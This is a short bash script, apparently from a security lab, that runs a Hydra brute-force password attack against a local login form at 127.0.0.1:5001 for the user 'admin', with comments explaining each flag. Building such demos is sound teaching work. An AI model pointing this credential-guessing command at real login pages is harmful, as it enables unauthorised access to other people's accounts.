#!/bin/bash

echo "============================================="
echo "Starting Hydra Brute-Force Attack Simulation"
echo "Target: http://127.0.0.1:5001/login"
echo "User: admin"
echo "Wordlist: wordlists/passwords.txt"
echo "============================================="

# Check if hydra is installed
if ! command -v hydra &> /dev/null
then
    echo "Error: hydra is not installed or not in your PATH."
    echo "Please install hydra (e.g., brew install hydra, sudo apt install hydra) and try again."
    exit 1
fi

# Run Hydra
# -l: Login name
# -P: Password list
# -s: Port
# http-post-form: Module to use
# "/login:username=^USER^&password=^PASS^:S=Login Successful!"
#   1. Path
#   2. POST data (replacing user/pass with placeholders)
#   3. Success string (if this string is found, the attempt succeeded)

# -V: Verbose mode (shows attempts)
# -f: Stop when password is found
hydra -V -f -l admin -P wordlists/passwords.txt -s 5001 127.0.0.1 http-post-form "/login:username=^USER^&password=^PASS^:S=Login Successful!"

echo "============================================="
echo "Attack Finished."
echo "============================================="
